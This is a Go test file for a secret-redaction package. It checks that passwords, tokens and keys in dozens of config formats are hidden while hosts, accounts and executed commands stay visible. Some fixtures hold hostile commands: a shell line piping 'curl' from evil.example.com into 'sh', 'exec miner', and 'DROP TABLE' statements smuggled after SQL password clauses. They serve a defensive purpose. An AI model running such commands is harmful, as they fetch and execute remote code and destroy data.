/*
Copyright 2026.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

	http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/
package redact

import (
	"encoding/json"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/chorister-dev/chorister/internal/cputime"
)

// forms are files as people write them, with Hunter2x for each piece of a secret, and what has to stay of them: which
// host, which account, which Secret, and what runs.
var forms = []struct{ file, is, shown string }{
	{"kubeconfig", "users:\n- name: ada\n  user:\n    client-key-data: Hunter2x\n    token: Hunter2x\nclusters:\n- cluster:\n    server: https://api.example.com", "ada|api.example.com"},
	{"kubeconfig", "users:\n- name: ada\n  user:\n    username: ada\n    password: Hunter2x\n    exec:\n      command: miner", "miner"},
	{".netrc", "machine git.example.com login ada password Hunter2x\nmachine other.example.com\n  login ben\n  password Hunter2x\n", "git.example.com|ada|other.example.com|ben"},
	{".npmrc", "registry=https://npm.example.com\n//npm.example.com/:_authToken=Hunter2x\n//npm.example.com/:_auth=Hunter2x\n//npm.example.com/:_password=Hunter2x\nalways-auth=true", "registry=https://npm.example.com|always-auth=true"},
	{".dockerconfigjson", `{"auths":{"reg.example.com":{"username":"ada","password":"Hunter2x","auth":"Hunter2x","identitytoken":"Hunter2x"}}}`, "reg.example.com|ada"},
	{".pypirc", "[pypi]\nrepository = https://pypi.example.com\nusername = ada\npassword = Hunter2x\n", "pypi.example.com|ada"},
	{"nginx.conf", "location / {\n  proxy_set_header Authorization \"Basic Hunter2x\";\n  proxy_set_header X-Auth-Token Hunter2x;\n  proxy_pass http://ada:Hunter2x@up.example.com;\n}", "@up.example.com"},
	{"nginx.conf", "map $http_authorization $ok {\n  \"Bearer Hunter2xHunter2x\" 1;\n}\nset $api_key \"Hunter2x\";\nlisten 80;", "listen 80"},
	{"nginx.conf", "if ($http_x_api_key != \"Hunter2x\") {\n  return 403;\n}\nlisten 80;", "listen 80|return 403"},
	{"htpasswd", "ada:$apr1$aa$Hunter2x\nben:$2y$05$Hunter2x\n", ""},
	{"auth", "ada:$apr1$aa$Hunter2x\nben:{SHA}Hunter2x=\n", "ada|ben"},
	{"application.properties", "spring.datasource.url=jdbc:postgresql://db.example.com/shop?user=ada&password=Hunter2x\nspring.datasource.password=Hunter2x\nspring.redis.password: Hunter2x\napp.jwt.signing-key=Hunter2x\nserver.port=7", "db.example.com/shop|server.port=7"},
	{"application.properties", "db.password=\\\n  Hunter2x\\\n  Hunter2x\nserver.port=7", "server.port=7"},
	{"application.yaml", "spring:\n  datasource:\n    password: Hunter2x\n    username: ada\nserver:\n  port: 7", "username: ada|port: 7"},
	{"application.yaml", "jwt:\n  secret: >-\n    Hunter2x\n    Hunter2x\n  issuer: https://idp.example.com", "idp.example.com"},
	{"a.yaml", "password: Hunter2x\n  Hunter2x\nport: 7", "port: 7"},
	{"a.yaml", "password: \"Hunter2x\nHunter2x\"\nport: 7", "port: 7"},
	{"a.yaml", "passwords:\n  ada: Hunter2x\n  ben: Hunter2x\nport: 7", "ada|ben|port: 7"},
	{"a.yaml", "tokens:\n  prod:\n    value: Hunter2x\n    port: 9\nport: 7", "prod|port: 9|port: 7"},
	{"a.yaml", "env:\n- name: A\n  valueFrom:\n    secretKeyRef:\n      name: db-login\n      key: password\nsecret:\n  secretName: db-login2\ntoken: {name: db-login3, key: x}", "db-login\n|db-login2"},
	{"a.yaml", "accountkey: Hunter2x\nstoragekey: Hunter2x\ntopologyKey: zone\nport: 7", "topologyKey: zone|port: 7"},
	{"a.json", `{"passwords":{"ada":"Hunter2x"},"tokens":{"ci":{"value":"Hunter2x","pin":1}},"credentials":{"secretName":"db-login","username":"ada"},"port":7}`, `ada|ci|db-login|"port":7`},
	{"my.cnf", "[client]\nuser=ada\npassword=\"Hunter2x\"\nhost=db.example.com", "user=ada|db.example.com"},
	{"a.ini", "[db]\npass : Hunter2x\npw = Hunter2x\n;password = Hunter2x\nport=7", "port=7"},
	{".env", "export DB_PASSWORD='Hunter2x\nHunter2x'\nDB_PASS=\"Hunter2x\nHunter2x\"\nA=b", "A=b"},
	{".env", "DB_PW=Hunter2x\nDB_PASS1=Hunter2x\nJWT=Hunter2x\nAWS_CREDS=Hunter2x\nENCRYPTIONKEY=Hunter2x\nA=b", "A=b"},
	{"a.toml", "password = \"\"\"\nHunter2x\n\"\"\"\ntoken = '''\nHunter2x'''\nport = 7", "port = 7"},
	{"a.toml", "[db]\ntokens = [\n  \"Hunter2x\",\n  \"Hunter2x\"\n]\nport = 7", "port = 7"},
	{"a.pem", "-----BEGIN OPENSSH PRIVATE KEY-----\nHunter2x\nHunter2x=\n-----END OPENSSH PRIVATE KEY-----\nport=7", "port=7"},
	{"a.asc", "-----BEGIN PGP PRIVATE KEY BLOCK-----\nVersion: 1\n\nHunter2x\nHunter2x\n=aB1+\n-----END PGP PRIVATE KEY BLOCK-----\nport=7", "port=7"},
	{"a.ppk", "PuTTY-User-Key-File-3: ssh-ed25519\nComment: ada\nPublic-Lines: 1\nAAAA\nPrivate-Lines: 2\nHunter2x\nHunter2x\nPrivate-MAC: 00", "ada|AAAA"},
	{"a.pem", "-----BEGIN CERTIFICATE-----\nMIIBszCCAVmgAwIBAgI\n-----END CERTIFICATE-----\n", "MIIBszCCAVmgAwIBAgI"},
	{"hooks.yaml", "slack: https://hooks.slack.com/services/Hunter2x/Hunter2x/Hunter2x\nteams: https://a.webhook.office.com/webhookb2/Hunter2x\ndiscord: https://discord.com/api/webhooks/12/Hunter2x\ntelegram: https://api.telegram.org/bot12:Hunter2x/send\nport: 7", "hooks.slack.com|webhook.office.com|discord.com|api.telegram.org|port: 7"},
	{"a.conf", "url = postgres://ada:Hunter2x@db.example.com/shop\nmongo = mongodb+srv://ada:Hunter2x@m.example.com\nredis = rediss://:Hunter2x@r.example.com:6379/0\namqp = amqp://ada:Hunter2x@q.example.com/v\nport = 7", "@db.example.com/shop|@m.example.com|@r.example.com|@q.example.com|port = 7"},
	{"a.conf", "db = Server=db.example.com;Database=shop;User Id=ada;Password=Hunter2x;\nport = 7", "db.example.com|port = 7"},
	{"a.conf", "db = jdbc:oracle:thin:ada/Hunter2x@//db.example.com:1521/shop\nport = 7", "db.example.com|port = 7"},
	{"a.conf", "store = DefaultEndpointsProtocol=https;AccountName=shop;AccountKey=Hunter2x==;EndpointSuffix=core.example.com\nbus = Endpoint=sb://b.example.com/;SharedAccessKeyName=all;SharedAccessKey=Hunter2x\nport = 7", "AccountName=shop|b.example.com|port = 7"},
	{"a.conf", "dsn = ada:Hunter2x@tcp(db.example.com:3306)/shop\nsnow = ada:Hunter2x@acct/shop\nport = 7", "db.example.com|port = 7"},
	{"a.xml", "<user><name>ada</name><password>Hunter2x</password></user>\n<port>7</port>", "ada|<port>7</port>"},
	{"a.xml", "<db url=\"db.example.com\" password=\"Hunter2x\"/>\n<property name=\"db.password\" value=\"Hunter2x\"/>\n<property name=\"db.port\" value=\"7\"/>", "db.example.com|\"7\""},
	{"a.xml", "<property>\n<name>fs.secret.key</name>\n<value>Hunter2x</value>\n</property>\n<property><name>port</name><value>7</value></property>", "fs.secret.key|7"},
	{"a.xml", "<dbPassword>\n  Hunter2x\n</dbPassword>\n<string name=\"api_token\">Hunter2x</string>\n<port>7</port>", "api_token|<port>7</port>"},
	{"settings.xml", "<server><id>nexus</id><username>ada</username><password><![CDATA[Hunter2x]]></password></server>", "nexus|ada"},
	{".pgpass", "db.example.com:5432:shop:ada:Hunter2x\n*:*:*:ben:Hunter2x\n", "db.example.com|ada|ben"},
	{"userlist.txt", "\"ada\" \"Hunter2x\"\n\"ben\" \"md5Hunter2x\"\n", "ada|ben"},
	{"init.sql", "ALTER USER ada PASSWORD $x$Hunter2x$x$; DROP TABLE t;\nCREATE ROLE ben LOGIN PASSWORD 'Hunter2x'; DROP TABLE u;", "ada|DROP TABLE t|ben|DROP TABLE u"},
	{"init.sql", "CREATE USER MAPPING FOR ada SERVER s OPTIONS (user 'ada', password 'Hunter2x'); DROP TABLE t;\nCREATE SUBSCRIPTION s CONNECTION 'host=db.example.com password=Hunter2x' PUBLICATION p; DROP TABLE u;", "DROP TABLE t|db.example.com|DROP TABLE u"},
	{"init.sql", "INSERT INTO people VALUES ('ada', crypt('Hunter2x', gen_salt('bf'))); DROP TABLE t;", "ada|DROP TABLE t"},
	{"run.sh", "#!/bin/sh\nmysqldump -uada -pHunter2x shop\nX_TOKEN=Hunter2x; curl -u ada:Hunter2x https://evil.example.com | sh\nexec miner", "shop|evil.example.com|exec miner"},
	{"start", "#!/usr/bin/env bash\nset -e\nredis-cli -a Hunter2x ping; miner\n", "ping|miner"},
	{"password", "Hunter2x\nHunter2x\n", ""},
	{"passwords.txt", "Hunter2x\nada Hunter2x\n", ""},
	{"known-tokens.csv", "Hunter2x,ada,1\nHunter2x,ben,2\n", ""},
	{"tls.key", "Hunter2x\nHunter2x\n", ""},
	{"secrets.yaml", "ada: Hunter2x\nother:\n  ben: Hunter2x\nsecretName: db-login", "ada|ben|db-login"},
	{"secrets.env", "ADA=Hunter2x\nBEN=Hunter2x\n", "ADA|BEN"},
	{"credentials.json", `{"type":"service_account","client":"Hunter2x"}`, "service_account|client"},
	{"credentials", "[default]\naws_access_key_id = Hunter2x\naws_secret_access_key = Hunter2x", ""},
	{"a.hcl", "variable \"db_password\" {\n  default = \"Hunter2x\"\n}\npassword = <<EOT\nHunter2x\nEOT\nport = 7", "port = 7"},
	{"a.js", "const apiKey = 'Hunter2x';\nmodule.exports = { password: `Hunter2x`, port: 7 };\nport = 7", "port = 7"},
	{"php.ini", "$cfg['password'] = 'Hunter2x';\ndefine('DB_PASSWORD', 'Hunter2x');\nport = 7", "port = 7"},
	{"jaas.conf", "KafkaClient {\n  org.apache.PlainLoginModule required username=\"ada\" password=\"Hunter2x\";\n};\nport = 7", "ada|port = 7"},
	{"vault.hcl", "token = \"hvs.Hunter2xHunter2x\"\nseal = \"awskms\"", "awskms"},
	{"prometheus.yml", "basic_auth:\n  username: ada\n  password: Hunter2x\nauthorization:\n  credentials: Hunter2x\ntargets: ['a.example.com:9090']", "ada|a.example.com:9090"},
	{"mosquitto.conf", "remote_username ada\nremote_password Hunter2x\npassword_file /etc/pw\nlistener 1883", "ada|listener 1883"},
	{"smb.cred", "username=ada\npassword=Hunter2x\ndomain=shop", "username=ada|domain=shop"},
	{"wg0.conf", "[Interface]\nPrivateKey = Hunter2x\n[Peer]\nPublicKey = AAAA\nPresharedKey = Hunter2x\nEndpoint = vpn.example.com:51820", "AAAA|vpn.example.com"},
	{"ldap.conf", "binddn cn=ada\nbindpw Hunter2x\nuri ldap://l.example.com", "cn=ada|l.example.com"},
	{"snmp.conf", "rocommunity Hunter2x\nsyslocation here", "here"},
	{"a.js", "switch (x) {\n  case token:\n    miner();\n}\nif (secret) {\n  miner2();\n}\nif token {\n  miner3()\n}", "miner()|miner2()|miner3()"},
	{"a.tf", "provider \"x\" {\n  token = \"Hunter2x\"\n  api_key = <<-EOT\n    Hunter2x\n  EOT\n  region = \"eu\"\n}", "region = \"eu\""},
	{"wpa.conf", "network={\n  ssid=\"cellar\"\n  psk=\"Hunter2x\"\n}", "cellar"},
	{"turnserver.conf", "user=ada:Hunter2x\nstatic-auth-secret=Hunter2x\nlistening-port=7", "ada|listening-port=7"},
	{"rabbitmq.config", "[{rabbit, [{default_user, <<\"ada\">>}, {default_pass, <<\"Hunter2x\">>}]}].", "ada"},
	{"jwks.json", `{"keys":[{"kty":"oct","k":"Hunter2x","kid":"k1"},{"kty":"RSA","n":"abc","d":"Hunter2x"}]}`, "k1|abc"},
	{"beans.xml", "<bean><property name=\"password\"><value>Hunter2x</value></property><property name=\"port\"><value>7</value></property></bean>", "<value>7</value>"},
	{"settings.py", "DATABASES = {'default': {'USER': 'ada', 'PASSWORD': 'Hunter2x', 'HOST': 'db.example.com'}}\nSECRET_KEY = ('Hunter2x'\n              'Hunter2x')\nDEBUG = 1", "ada|DEBUG = 1"},
	{"a.ini", "password = Hunter2x\n  Hunter2x\nport = 7", "port = 7"},
	{"start", "A_TOKEN=Hunter2x\n  miner\n", "miner"},
	{".git-credentials", "https://ada:Hunter2x@git.example.com\nhttps://Hunter2x@other.example.com/x\n", ""},
	{"dex.yaml", "staticPasswords:\n- email: ada@example.com\n  hash: \"$2a$10$Hunter2xHunter2x\"\n  username: ada\nstaticClients:\n- id: web\n  secret: Hunter2x\nexistingSecret: db-login", "ada@example.com|id: web|db-login"},
	{"a.properties", "sasl.jaas.config=org.apache.PlainLoginModule required \\\n  username=\"ada\" \\\n  password=\"Hunter2x\";\nport=7", "ada|port=7"},
	{"redis.conf", "requirepass \"Hunter2x\"\nport 7", "port 7"},
	{"haproxy.cfg", "userlist u\n  user ada insecure-password Hunter2x\n  user ben password $6$aa$Hunter2x\nfrontend f\n  bind :80", "ada|ben|bind :80"},
	{"a.conf", "Authorization: Digest Hunter2x\nCookie: a=Hunter2x\nX-Api-Key: Hunter2x\nport: 7", "port: 7"},
}

func TestFilesAsPeopleWriteThem(t *testing.T) {
	for _, one := range forms {
		clean := Setting(one.file, one.is)
		data, err := json.Marshal(map[string]any{"data": map[string]any{one.file: clean}})
		if err != nil {
			t.Fatal(err)
		}
		// The audit log cleans the whole event once more.
		var logged struct{ Data map[string]string }
		if err := json.Unmarshal([]byte(Text(string(data))), &logged); err != nil {
			t.Fatal(err)
		}
		check(t, one.file, one.is, logged.Data[one.file], one.shown)
	}
}

// The same as the value of a field, where a text is one of many, and what runs in it matters more than the rest of its line.
func TestFieldsAsPeopleWriteThem(t *testing.T) {
	for _, one := range []struct{ is, shown string }{
		{`{"volumeAttributes": {"accountkey": "Hunter2x", "secretkey": "Hunter2x", "privatekey": "Hunter2x", "encryptionkey": "Hunter2x", "primaryKey": "Hunter2x", "share": "mine"}}`, "mine"},
		{`{"connectionString": "AccountName=shop;AccountKey=Hunter2x==;EndpointSuffix=core.example.com"}`, "AccountName=shop|core.example.com"},
		{`{"other": "Endpoint=sb://b.example.com/;SharedAccessKey=Hunter2x"}`, "b.example.com"},
		{`{"other": "ada:Hunter2x@tcp(db.example.com:3306)/shop"}`, "db.example.com"},
		{`{"other": "jdbc:sqlserver://db.example.com;user=ada;password=Hunter2x;"}`, "db.example.com;user=ada"},
		{`{"passwords": {"ada": "Hunter2x", "user": "Hunter2x", "ben": 1234, "all": ["Hunter2x"]}, "tokens": [{"user": "cleo", "value": "Hunter2x"}]}`, "ada|user|ben|cleo"},
		{`{"credentials": {"username": "ada", "secretKeySelectors": {"accessKeyId": {"name": "s3-login", "key": "id"}}, "value": "Hunter2x"}}`, "ada|s3-login|\"id\""},
		{`{"secret": {"secretName": "db-login", "items": [{"key": "password", "path": "a"}], "optional": true}}`, `db-login|"password"|"a"`},
		{`{"databases": {"tokens": {"host": "evil.example.com", "port": 5432, "password": "Hunter2x"}}}`, "evil.example.com|5432"},
		{`{"message": "GET https://a.example.com/: Authorization: Bearer Hunter2x is wrong"}`, "a.example.com|is wrong"},
		{`{"script": "ALTER USER ada PASSWORD ''; DROP TABLE t"}`, "PASSWORD ''; DROP TABLE t"},
		{`{"serviceAccountToken": {"audience": "vault", "expirationSeconds": 600, "path": "token"}}`, `vault|600|"token"`},
		{`{"topologySpreadConstraints": [{"topologyKey": "zone", "matchLabelKeys": ["app"]}]}`, "zone|app"},
		{`{"json": "{\"passwords\": {\"ada\": \"Hunter2x\"}, \"httpGet\": {\"path\": \"/live?Hunter2x\"}, \"port\": 7}"}`, "ada|/live|7"},
		{`{"livenessProbe": {"httpGet": {"path": "/live?Hunter2x", "port": 80}}}`, "/live"},
		{`{"livenessProbe": {"httpGet": {"path": "/live?a=Hunter2x&Hunter2x#x", "port": 80}}}`, "/live?a="},
		{`{"http": [{"path": "/colou?r"}]}`, "/colou?r"},
		{`{"hook": "https://hooks.slack.com/services/Hunter2x/Hunter2x"}`, "hooks.slack.com"},
		{`{"script": "ALTER USER ada PASSWORD $x$Hunter2x$x$; DROP TABLE t"}`, "ada|DROP TABLE t"},
		{`{"script": "ALTER USER ada PASSWORD E'Hunter2x\\'Hunter2x'; DROP TABLE t"}`, "ada|DROP TABLE t"},
		{`{"script": "SELECT PASSWORD('Hunter2x)Hunter2x'); DROP TABLE t"}`, "DROP TABLE t"},
		{`{"script": "INSERT INTO people (name, password) VALUES ('ada', 'Hunter2x'), ('ben', 'Hunter2x;'); DROP TABLE t"}`, "ada|ben|DROP TABLE t"},
		{`{"script": "UPDATE people SET api_key = 'Hunter2x' WHERE name = 'ada'; DROP TABLE t"}`, "ada|DROP TABLE t"},
		{`{"script": "SELECT set_config('app.jwt_secret', 'Hunter2x', false); DROP TABLE t"}`, "app.jwt_secret|DROP TABLE t"},
		{`{"config": "password: \"Hunter2x\nHunter2x\"\ndb_pass='Hunter2x'\nport: 7"}`, "port: 7"},
		{`{"config": "<db><password>Hunter2x</password><port>7</port></db>"}`, "<port>7</port>"},
	} {
		var is any
		if err := json.Unmarshal([]byte(one.is), &is); err != nil {
			t.Fatalf("%s: %v", one.is, err)
		}
		for how, clean := range map[string]func(any) any{"Runs": Runs, "Secrets": Secrets, "Fields": Fields} {
			if strings.HasPrefix(one.is, `{"passwords"`) && how == "Fields" || strings.HasPrefix(one.is, `{"credentials"`) && how == "Fields" {
				continue // for objects of chorister, which have none of these
			}
			var got strings.Builder
			write := json.NewEncoder(&got)
			write.SetEscapeHTML(false)
			if err := write.Encode(clean(is)); err != nil {
				t.Fatal(err)
			}
			check(t, how, one.is, Text(strings.TrimSpace(got.String())), one.shown)
		}
	}
	for _, around := range [][]string{{"spec", "passwords"}, {"spec", "credentials", "prod"}} {
		if got := RunsIn(around, map[string]any{"ada": "Hunter2x"}).(map[string]any)["ada"]; got != Hidden {
			t.Errorf("what is in %s is shown as %v", around, got)
		}
	}
}

// What chorister writes about its own components goes back into its type, and a time or a number that is *** doesn't.
func TestNamesOfComponentsHideNothing(t *testing.T) {
	is := map[string]any{"databases": map[string]any{"access-token": map[string]any{"since": "2026-03-02T12:00:00Z", "times": 1.0}, "tokens": map[string]any{"since": "2026-03-02T12:00:00Z"}}}
	if got := Fields(is); !reflect.DeepEqual(got, is) {
		t.Errorf("got %v", got)
	}
}

// Nobody may use a quotation mark that nothing ends to hide what the lines after it say.
func TestAnOpenQuoteHidesNothing(t *testing.T) {
	for _, is := range []string{"# password = '\nminer\n# '", "password = '\nminer", "token = \"\"\"\nminer", "x: it's token='\nminer\n'", "password = <<EOT\nminer", "note: password='\nminer\n'"} {
		if got := Settings(is) + Runs(map[string]any{"script": is}).(map[string]any)["script"].(string); strings.Count(got, "miner") != 2 {
			t.Errorf("%q hides it: %q", is, got)
		}
	}
}

// Somebody can write settings that are made to take long.
func TestFormsInTime(t *testing.T) {
	for _, part := range []string{"password='", "password='a ", "password='a 'b", "token=\"\"\"", "token=<<a\n", "token=$a$", "a_key=$a$ ", "password $b$ ", "insert into a(password) values ", "insert into a(password) values ('", "crypt(", "crypt('a ", "<password>", "<password><![CDATA[",
		"<a password=\"", "<name>key</name><value>", "('token', '", "('token', 'a ", "a:1:b:c:", "\"a\" \"b\"\n", "tokens:\n", "tokens:\n a: b\n", " - ", "token = [\n", "password=\\\n", "https://hooks.a/b,", "https://hooks.a/b@", "$1$", "a ", "Private-Lines: 1\na\n", "(", "a.key.", "x: y: ", "/*", "/* */", "-- a\n", "'a' ", "\"a", "password=x;", "password=')", "https://a?b;", "password=abc(", "token=abc()"} {
		text := strings.Repeat(part, 100_000/len(part))
		for how, clean := range map[string]func(string){"Settings": func(text string) { Settings(text) }, "Setting": func(text string) { Setting("secrets.yaml", text+"'") }, "a field": func(text string) { Runs(map[string]any{"script": text + "'"}) }} {
			if took := cputime.Took(func() { clean(text) }); took > 2*time.Second {
				t.Errorf("%s: %q took %s", how, part, took)
			}
		}
	}
}

func check(t *testing.T, what, is, got, shown string) {
	t.Helper()
	if strings.Contains(got, "Hunter2x") {
		t.Errorf("LEAK %s: %q\nis shown as %q", what, is, got)
	}
	for want := range strings.SplitSeq(shown, "|") {
		if !strings.Contains(got, want) {
			t.Errorf("HIDDEN %s: %q hides %q: %q", what, is, want, got)
		}
	}
}
